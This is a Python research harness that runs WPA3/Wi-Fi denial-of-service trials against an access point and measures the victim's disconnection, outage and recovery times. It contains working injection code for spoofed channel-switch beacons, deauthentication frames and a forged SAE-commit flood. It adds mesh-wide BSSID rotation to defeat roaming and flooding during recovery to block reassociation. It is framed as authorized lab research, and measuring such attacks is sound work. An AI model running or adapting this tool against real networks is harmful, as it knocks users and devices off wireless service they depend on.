#!/usr/bin/env python3
"""
run_experiment.py — Orchestrate a WPA3 attack trial with real measurement.

Drives the attack on the monitor interface (Alfa) while measuring the effect
on a victim associated on THIS host (e.g. the internal Intel card), using
nl80211 events + ping as ground truth. Computes, over N trials:
  - disconnection rate (%)
  - mean time-to-disconnect (s)
  - mean frames injected before disconnect
  - mean recovery time (s)

Supported attacks: csa (CSA beacon spoofing), deauth (classic baseline).
SAE commit flooding has its own threshold tool (sae_flood.py).

Example:
  sudo python3 run_experiment.py --attack csa \\
      -i wlx00c0cab5823c --victim wlp0s20f3 \\
      -b 00:0A:52:08:B3:F6 -s gnyoi.com -c 1 --target-channel 11 \\
      --trials 30 -o ../results/csa_gnyoi_wpa2.csv

For authorized security research on your own equipment only.
"""

import argparse
import csv
import statistics as stats
import threading
import time

import lib_testbed as L


# --------------------------------------------------------------------------- #
# Injectors (run in a thread, stop via flag)
# --------------------------------------------------------------------------- #
class Injector:
    def __init__(self, iface, channel=None):
        self.iface = iface
        self.channel = channel
        self._stop = False
        self.sent = 0
        self._thr = None

    def start(self, frame_fn, interval):
        """frame_fn() -> a (possibly fresh) frame; sent every `interval`s."""
        self._stop = False
        self.sent = 0

        def loop():
            from scapy.all import sendp
            while not self._stop:
                try:
                    sendp(frame_fn(), iface=self.iface, verbose=False)
                    self.sent += 1
                except OSError:
                    # monitor vif dropped (e.g. mt7921 reset under sustained
                    # injection -> "Network is down"); revive it and keep going.
                    L.run(f"ip link set {self.iface} up")
                    if self.channel:
                        L.run(f"iw dev {self.iface} set channel {self.channel}")
                    time.sleep(0.3)
                    continue
                time.sleep(interval)

        self._thr = threading.Thread(target=loop, daemon=True)
        self._thr.start()

    def stop(self):
        self._stop = True
        if self._thr:
            self._thr.join(timeout=2)


class SaeFlooder:
    """Background SAE-commit flood for the combined CSA+SAE attack (N1). Injects
    forged SAE commits (distinct spoofed MAC each) at a fixed rate on the attacker
    monitor iface, via a raw socket + pre-built pool. Meant to run for the WHOLE
    trial (eviction window AND recovery window) so it can contest the evicted
    client's re-association, not just load the AP."""

    def __init__(self, iface, bssid, rate, channel=None, pool_size=512, kind="sae"):
        self.iface = iface
        self.bssid = bssid
        self.rate = rate
        self.channel = channel
        self.kind = kind
        if kind == "noise":   # RF-congestion control: non-SAE channel occupancy
            self.pool = [bytes(L.craft_noise_frame()) for _ in range(pool_size)]
        else:
            self.pool = [bytes(L.craft_sae_commit(bssid, L.random_mac()))
                         for _ in range(pool_size)]
        self._stop = False
        self._thr = None
        self.sent = 0

    def _loop(self):
        import socket
        try:
            s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            s.bind((self.iface, 0))
        except OSError as e:
            print(f"[!] SAE flooder raw socket failed: {e}")
            return
        interval = 1.0 / self.rate if self.rate > 0 else 0.0
        i, n = 0, len(self.pool)
        while not self._stop:
            try:
                s.send(self.pool[i % n])
            except OSError:
                L.run(f"ip link set {self.iface} up")
                if self.channel:
                    L.run(f"iw dev {self.iface} set channel {self.channel}")
                time.sleep(0.2)
                continue
            i += 1
            self.sent += 1
            if interval:
                time.sleep(interval)
        s.close()

    def start(self):
        self._stop = False
        self.sent = 0
        self._thr = threading.Thread(target=self._loop, daemon=True)
        self._thr.start()

    def stop(self):
        self._stop = True
        if self._thr:
            self._thr.join(timeout=2)


# --------------------------------------------------------------------------- #
# Attack frame factories
# --------------------------------------------------------------------------- #
def make_csa_factory(args, attacker_iface):
    """Return a function producing CSA beacons. With --bssids (N2, mesh-aware) it
    builds one CSA beacon per mesh node and ROTATES them round-robin, so a victim
    that roams to any covered sibling BSSID is evicted there too."""
    bssids = ([b.strip() for b in args.bssids.split(",") if b.strip()]
              if args.bssids else [args.bssid])
    frames = []
    for b in bssids:
        real = L.sniff_beacon(attacker_iface, b, timeout=5)
        if real is not None:
            print(f"[*] Cloned real beacon from {b}")
            frames.append(L.build_csa_from_beacon(real, args.target_channel,
                                                  mode=1, count=args.count))
        else:
            print(f"[!] No beacon from {b}; crafted fallback")
            frames.append(L.craft_csa_beacon(b, args.ssid, args.channel,
                                             args.target_channel, count=args.count))
    print(f"[*] CSA targets ({len(frames)}): {', '.join(bssids)}")
    if len(frames) == 1:
        f0 = frames[0]
        return lambda: f0
    state = {"i": 0}

    def fn():
        fr = frames[state["i"] % len(frames)]
        state["i"] += 1
        return fr
    return fn


def make_deauth_factory(args):
    if not args.client:
        raise SystemExit("--client <MAC> required for deauth attack.")
    to_client = L.craft_deauth(args.bssid, args.client)
    to_ap = L.craft_deauth(args.client, args.bssid)
    state = {"i": 0}

    def fn():
        state["i"] ^= 1
        return to_client if state["i"] else to_ap
    return fn


# --------------------------------------------------------------------------- #
# Trial loop
# --------------------------------------------------------------------------- #
def run_trials(args, attacker_iface, frame_fn, interval):
    gw = args.gateway or L.default_gateway(args.victim)
    if not gw:
        print("[!] No gateway found for victim; ping metric disabled.")
    base = L.get_link(args.victim)
    pmf = L.get_pmf(args.victim)
    print(f"[*] Victim baseline: {base} | PMF={pmf}")
    print(f"[*] Gateway for ping: {gw}")

    # provenance: a BSSID-pinned victim NM profile snaps the radio straight back
    # to the AP channel and masks the real outage (the 6 ms 'recovery' artefact).
    # nmcli keys the profile by NAME==SSID, so the probe is only meaningful when an
    # --ssid was given (the E0 deauth command omits it -> would always read False
    # and leak an nmcli error to stderr).
    ssid_for_lock = (args.ssid or "").strip()
    if not ssid_for_lock:
        bssid_locked = False
        print("[*] Victim NM profile BSSID-lock: unknown (no --ssid given)")
    else:
        _, lock_out, _ = L.run(f"nmcli -g 802-11-wireless.bssid connection "
                               f"show '{ssid_for_lock}' 2>/dev/null")
        bssid_locked = bool(lock_out.strip())
        if bssid_locked:
            print(f"[*] Victim NM profile BSSID-lock: LOCKED {lock_out.strip()}")
            if not args.no_bssid_lock:
                print("[!] WARNING: BSSID-locked profile -> channel snapback will mask the "
                      "real outage; use --no-bssid-lock (SSID-only profile) for the DoS run")
        else:
            print("[*] Victim NM profile BSSID-lock: none (SSID-only)")

    watcher = L.EventWatcher(args.victim)
    watcher.start()
    pinger = L.PingMonitor(gw) if gw else None
    if pinger:
        pinger.start()
    time.sleep(2)  # let monitors warm up

    rows = []
    inj = Injector(attacker_iface, args.channel)
    target = args.bssid.lower()
    ssid = (args.ssid or "").strip()

    for trial in range(1, args.trials + 1):
        # keep the attacker monitor iface alive and on-channel (mt7921 monitor
        # vifs drop under sustained injection -> would silently send 0 frames).
        L.run(f"ip link set {attacker_iface} up")
        L.set_channel(attacker_iface, args.channel)

        # ensure the victim is associated AND reachable before starting. With
        # --no-bssid-lock we accept any node of the SSID (representative IoT client,
        # no channel snapback); otherwise we pin the target BSSID for a single-node
        # run. We also require a fresh successful ping so a leading non-attack outage
        # (DHCP/ARP after the prior trial's reconnect, or residual outage bleeding
        # past --pause) is not attributed to THIS trial's window (claim (c) bias).
        for _ in range(args.recovery_timeout):
            link = L.get_link(args.victim)
            if args.no_bssid_lock:
                assoc = link.get("connected") and (link.get("ssid") or "").strip() == ssid
            else:
                assoc = link.get("connected") and (link.get("bssid") or "").lower() == target
            reachable = (pinger.first_up_after(time.time() - 1.0) is not None
                         if (pinger and assoc) else True)
            if assoc and reachable:
                break
            time.sleep(1)

        t0 = time.time()
        # N1: start the concurrent flood FIRST so it contests the whole trial
        # (eviction + recovery), then the CSA injector. Both share the one monitor
        # iface. --sae-flood = the attack; --noise-flood = the RF-congestion control.
        flooder = None
        flood_rate = args.sae_flood or args.noise_flood
        flood_kind = "noise" if args.noise_flood else "sae"
        if flood_rate:
            flooder = SaeFlooder(attacker_iface, args.bssid, flood_rate,
                                 channel=args.channel, kind=flood_kind)
            flooder.start()
        inj.start(frame_fn, interval)

        reacted_ts = bl_ts = None
        disc_ev = None
        svc_ev = None   # service/link loss WITHOUT a true iw eviction (claim c, NOT b)
        # frames injected at the INSTANT the disconnect is first observed. In the
        # window path the loop keeps injecting for the whole window, so inj.sent at
        # the end (~window/interval frames) is NOT "frames before disconnect" --
        # snapshot it here so the column means the same thing in both modes.
        frames_at_disc = None
        if args.stop_on_first:
            # LEGACY path: stop at the first observed EFFECT. It reproduces the
            # original E0/E1 disconnected/ttd TIMING only for trials with a true iw
            # eviction (over the CLEANED KEYS_DISC); a ping/link-only stop is now
            # reclassified as service_loss (claim c), NOT a true disconnect.
            deadline = t0 + args.max_duration
            while time.time() < deadline:
                if reacted_ts is None:
                    r = watcher.reaction_after(t0)
                    reacted_ts = r[0] if r else None
                if bl_ts is None:
                    b = watcher.beaconloss_after(t0)
                    bl_ts = b[0] if b else None
                ev = watcher.disconnect_after(t0)
                ping_down = pinger.first_down_after(t0) if pinger else None
                if ev:                       # TRUE disassociation -> claim (b)
                    disc_ev = ev
                    frames_at_disc = inj.sent
                    break
                # service/link loss is a SEPARATE outcome: it stops the legacy loop
                # but must NOT count as a true disconnect (no iw eviction observed),
                # else it re-pollutes true_disc_rate and the reason/origin breakdown.
                if ping_down and ping_down - t0 > 1.0:
                    svc_ev = (ping_down, "ping-down")
                    break
                if not L.get_link(args.victim).get("connected"):
                    svc_ev = (time.time(), "link-down")
                    break
                time.sleep(0.2)
        else:
            # DEFAULT sustained-window path: inject for the WHOLE window and never
            # break on the CSA obey-event; let ping ground-truth the real outage.
            deadline = t0 + args.window
            while time.time() < deadline:
                if reacted_ts is None:
                    r = watcher.reaction_after(t0)
                    reacted_ts = r[0] if r else None
                if bl_ts is None:
                    b = watcher.beaconloss_after(t0)
                    bl_ts = b[0] if b else None
                if disc_ev is None:
                    disc_ev = watcher.disconnect_after(t0)  # record, do NOT break
                    if disc_ev is not None:
                        frames_at_disc = inj.sent  # snapshot at first disconnect
                time.sleep(0.2)

        frames_sent = inj.sent
        # t_end bounds the ANALYSIS window (injection just ended); take it BEFORE
        # inj.stop() so the join/scapy tail (up to ~2s) does not pull post-injection
        # flapping into outage_stats/count_disc/count_chswitch.
        t_end = time.time()
        inj.stop()
        t_stop = time.time()   # injection fully stopped; measure recovery from here

        reacted = reacted_ts is not None
        disconnected = disc_ev is not None
        ttr = round(reacted_ts - t0, 3) if reacted else None
        ttd = round(disc_ev[0] - t0, 3) if disconnected else None
        disc_meta = L.EventWatcher.parse_disc(disc_ev[1]) if disconnected else {}
        # beacon-loss-floor sanity check is CSA-specific physics: a client only
        # loses service that fast via beacon loss after obeying a spoofed CSA. For
        # deauth (E0) a reason-7/by-AP eviction is legitimately near-instant, so the
        # warning would fire on every correct deauth trial -- scope it out.
        if (args.attack == "csa" and ttd is not None and ttd < 0.7
                and disc_meta.get("origin") != "by_ap"):
            print(f"  [!] suspect ttd={ttd}s < beacon-loss floor (~0.7s) "
                  "-- possible mis-classification")
        stats_w = pinger.outage_stats(t0, t_end) if pinger else {}
        n_reassocs = watcher.count_disc(t0, t_end)
        n_chswitches = watcher.count_chswitch(t0, t_end)
        saw_unprot = watcher.saw_unprotected(t0, t_end)
        # service loss WITHOUT a true iw eviction = claim (c) without (b). In the
        # legacy path svc_ev flags it; in the default window path (where svc_ev is
        # never set) derive it from a SUSTAINED outage. A single blocked `ping -W1`
        # probe already owns ~1.2s, so a duration gate would fire on one benign drop;
        # require >=2 CONSECUTIVE down samples (~2.4s) instead -- a real outage, not a
        # blip. pct_down/longest_outage_s/n_outages stay the continuous truth. This
        # flag is exclusive with `disconnected` (claim c WITHOUT b) -- hence the name.
        service_loss_no_evict = (svc_ev is not None) or (
            not disconnected and (stats_w.get("max_consec_down") or 0) >= 2)

        # recovery = service-restored time measured AFTER injection stops (only
        # meaningful once there was a real outage to recover from). Ping is the
        # primary signal; with no gateway we fall back to iw link-state so the
        # documented no-ping path still yields a measurable recovery_time_s.
        recovery = None
        if disconnected or service_loss_no_evict:
            rec_deadline = t_stop + args.recovery_timeout
            while time.time() < rec_deadline:
                # ping is the preferred signal, but link re-association is a SEPARATE
                # fallback (not elif): on the --gateway path ICMP may stay filtered /
                # 8.8.8.8 may flap / the victim may reconnect to another mesh node
                # while the link is in fact back -- without this, recovery_time_s
                # silently regressed to None for every documented run.
                if pinger:
                    up = pinger.first_up_after(t_stop)
                    if up:
                        recovery = round(up - t_stop, 3)
                        break
                if L.get_link(args.victim).get("connected"):
                    recovery = round(time.time() - t_stop, 3)
                    break
                time.sleep(0.3)

        # stop the SAE flood only AFTER recovery has been measured, so it contested
        # the re-association attempt throughout the recovery window.
        sae_frames = None
        if flooder:
            flooder.stop()
            sae_frames = flooder.sent

        rows.append({
            "trial": trial,
            "reacted": reacted,
            "time_to_reaction_s": ttr,
            "beacon_loss": bl_ts is not None,
            "disconnected": disconnected,
            "service_loss_no_evict": service_loss_no_evict,
            "flood_kind": flood_kind if flooder else "",
            "sae_flood_frames": sae_frames,
            "time_to_disconnect_s": ttd,
            "disc_reason": disc_meta.get("reason"),
            "disc_origin": disc_meta.get("origin", ""),
            "mfp_unprot_seen": saw_unprot,
            "n_chswitches": n_chswitches,
            "n_reassocs": n_reassocs,
            "service_down_pct": stats_w.get("pct_down"),
            "longest_outage_s": stats_w.get("longest_outage_s"),
            "n_outages": stats_w.get("n_outages"),
            "n_ping_samples": stats_w.get("n_samples"),
            "frames_before_disconnect": frames_at_disc if disconnected else None,
            "frames_total": frames_sent,
            "recovery_time_s": recovery,
            "bssid_locked": bssid_locked,
            "pmf": pmf,
            "timestamp": L.now_iso(),
        })
        print(f"  Trial {trial}/{args.trials}: reacted={reacted} ttr={ttr} "
              f"disc={disconnected} ttd={ttd} "
              f"r{disc_meta.get('reason')}/{disc_meta.get('origin', '')} "
              f"down%={stats_w.get('pct_down')} longest={stats_w.get('longest_outage_s')} "
              f"frames={frames_sent}")
        # incremental save: rewrite the CSV after every trial so a Ctrl-C
        # never loses the trials already collected.
        if args.output:
            with open(args.output, "w", newline="") as f:
                w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
                w.writeheader()
                w.writerows(rows)
        time.sleep(args.pause)

    watcher.stop()
    if pinger:
        pinger.stop()
    return rows, base, pmf


def summarize(rows, attack="csa"):
    from collections import Counter
    n = len(rows)
    reacted = [r for r in rows if r["reacted"]]
    disc = [r for r in rows if r["disconnected"]]
    reaction_rate = 100.0 * len(reacted) / n if n else 0.0
    true_disc_rate = 100.0 * len(disc) / n if n else 0.0
    ttrs = [r["time_to_reaction_s"] for r in reacted if r["time_to_reaction_s"] is not None]
    ttds = [r["time_to_disconnect_s"] for r in disc if r["time_to_disconnect_s"] is not None]
    longest = [r["longest_outage_s"] for r in rows if r["longest_outage_s"] is not None]
    downpct = [r["service_down_pct"] for r in rows if r["service_down_pct"] is not None]
    reassocs = [r["n_reassocs"] for r in rows]
    # service-affected = lost service whether or not a true eviction also fired
    # (service_loss_no_evict is EXCLUSIVE with disconnected by construction, so the
    # union is the honest 'any service loss' count -- never sum the flag alone).
    sl_no_evict = [r for r in rows if r["service_loss_no_evict"]]
    affected = [r for r in rows if r["disconnected"] or r["service_loss_no_evict"]]
    sl_rate = 100.0 * len(sl_no_evict) / n if n else 0.0
    affected_rate = 100.0 * len(affected) / n if n else 0.0
    breakdown = Counter(f"reason={r['disc_reason']},origin={r['disc_origin']}" for r in disc)

    def ms(x):
        return (round(stats.mean(x), 3),
                round(stats.pstdev(x), 3) if len(x) > 1 else 0.0) if x else (None, None)

    def med(x):
        return round(stats.median(x), 3) if x else None

    label_a = ("CSA reaction rate (MFP bypass)" if attack == "csa"
               else "reaction/eviction rate        ")
    print("\n" + "=" * 60)
    print(f"  SUMMARY ({n} trials, attack={attack})")
    print(f"  (a) {label_a} : {reaction_rate:.1f}%  ({len(reacted)}/{n})")
    print(f"      time-to-reaction  : mean={ms(ttrs)[0]}s  std={ms(ttrs)[1]}s  "
          f"(chsw cycles seen: {sum(r['n_chswitches'] for r in rows)})")
    print(f"  (b) TRUE disconnect rate           : {true_disc_rate:.1f}%  ({len(disc)}/{n})")
    print(f"      time-to-disconnect: mean={ms(ttds)[0]}s  std={ms(ttds)[1]}s")
    print(f"      reason/origin     : {dict(breakdown)}")
    # (c) aggregates are over trials WITH ping samples only -- print the denominator
    # so a smaller-than-n base cannot be mistaken for an all-trials mean.
    print("  (c) SERVICE DoS (sustained window):")
    print(f"      service-down      : mean={ms(downpct)[0]}%  (over {len(downpct)}/{n} trials w/ ping)")
    print(f"      longest outage    : median={med(longest)}s  max={max(longest) if longest else None}s")
    print(f"      re-eviction cycles: mean={ms(reassocs)[0]} (debounced lower bound)")
    print(f"      service-loss (no eviction): {sl_rate:.1f}%  ({len(sl_no_evict)}/{n})")
    print(f"      ANY service-affected       : {affected_rate:.1f}%  ({len(affected)}/{n})")
    print("=" * 60)
    return {"trials": n,
            "reaction_rate_pct": round(reaction_rate, 1),
            "ttr_mean_s": ms(ttrs)[0],
            "true_disconnect_rate_pct": round(true_disc_rate, 1),
            "ttd_mean_s": ms(ttds)[0], "ttd_std_s": ms(ttds)[1],
            "service_metric_trials": len(downpct),
            "median_longest_outage_s": med(longest),
            "max_longest_outage_s": max(longest) if longest else None,
            "mean_service_down_pct": ms(downpct)[0],
            "mean_n_reassocs": ms(reassocs)[0],
            "service_loss_no_evict_rate_pct": round(sl_rate, 1),
            "any_service_affected_rate_pct": round(affected_rate, 1),
            "reason_origin_breakdown": dict(breakdown)}


def main():
    p = argparse.ArgumentParser(description="WPA3 attack experiment runner")
    p.add_argument("--attack", required=True, choices=["csa", "deauth"])
    p.add_argument("-i", "--interface", required=True, help="Attacker monitor iface (Alfa)")
    p.add_argument("--victim", required=True, help="Victim managed iface on this host")
    p.add_argument("-b", "--bssid", required=True, help="Target AP BSSID")
    p.add_argument("--bssids", default="",
                   help="N2 mesh-aware: comma-separated BSSIDs to rotate CSA across "
                        "(defeats roaming escape); overrides single -b for CSA frames")
    p.add_argument("-s", "--ssid", default="", help="Target SSID (csa fallback)")
    p.add_argument("-c", "--channel", type=int, required=True, help="AP current channel")
    p.add_argument("--target-channel", type=int, default=None,
                   help="CSA: channel to switch victim to (default: a far channel)")
    p.add_argument("--client", help="Victim MAC (required for deauth)")
    p.add_argument("--count", type=int, default=2, help="CSA switch count field")
    p.add_argument("--interval", type=float, default=0.1,
                   help="Inter-frame interval (csa~0.1s beacon, deauth~0.02s)")
    p.add_argument("--trials", type=int, default=30)
    p.add_argument("--window", type=float, default=15.0,
                   help="Sustained injection window per trial (s); DEFAULT DoS mode")
    p.add_argument("--stop-on-first", action="store_true",
                   help="Legacy: stop at first effect; reproduces original E0/E1 ttd "
                        "for true iw evictions (ping/link-only stops -> service_loss)")
    p.add_argument("--no-bssid-lock", action="store_true",
                   help="Victim readiness requires SSID match only (representative IoT client)")
    p.add_argument("--sae-flood", type=float, default=0,
                   help="N1: concurrently flood SAE commits at this rate (fps) for the "
                        "whole trial (window+recovery) to contest re-association; 0=off")
    p.add_argument("--noise-flood", type=float, default=0,
                   help="N1 CONTROL: same as --sae-flood but injects non-SAE channel "
                        "noise (random-addressed frames) to isolate RF contention; 0=off")
    p.add_argument("--max-duration", type=int, default=15,
                   help="Max seconds to inject per trial in --stop-on-first mode")
    p.add_argument("--recovery-timeout", type=int, default=30)
    p.add_argument("--pause", type=int, default=5, help="Pause between trials")
    p.add_argument("--gateway", help="IP to ping (default: victim's gateway)")
    p.add_argument("-o", "--output", default="experiment_results.csv")
    args = p.parse_args()

    if args.sae_flood and args.noise_flood:
        raise SystemExit("--sae-flood and --noise-flood are mutually exclusive "
                         "(noise is the control for the SAE flood).")

    # --no-bssid-lock matches victim readiness on SSID, so an SSID is mandatory;
    # without it `link_ssid == ""` is never true and every trial burns the full
    # --recovery-timeout then injects against a never-confirmed victim.
    if args.no_bssid_lock and not (args.ssid or "").strip():
        raise SystemExit("--no-bssid-lock requires -s/--ssid (readiness matches on SSID).")

    import sys
    if not args.stop_on_first and any(
            a == "--max-duration" or a.startswith("--max-duration=") for a in sys.argv):
        print(f"[!] --max-duration is ignored without --stop-on-first; the default "
              f"sustained-window path uses --window={args.window}s.")

    L.require_root()

    if args.target_channel is None:
        args.target_channel = 11 if args.channel <= 14 else 36

    # Put attacker in monitor mode on the AP channel
    print(f"[*] Setting {args.interface} to monitor on channel {args.channel}")
    L.set_monitor(args.interface, args.channel)

    if args.attack == "csa":
        frame_fn = make_csa_factory(args, args.interface)
        interval = args.interval
    else:
        frame_fn = make_deauth_factory(args)
        interval = min(args.interval, 0.02)

    try:
        rows, _, _ = run_trials(args, args.interface, frame_fn, interval)
    except KeyboardInterrupt:
        print(f"\n[!] Interrupted — partial results already saved to {args.output}")
        return

    # write per-trial CSV
    if rows:
        with open(args.output, "w", newline="") as f:
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
        print(f"\n[+] Per-trial results -> {args.output}")
    summarize(rows, args.attack)


if __name__ == "__main__":
    main()
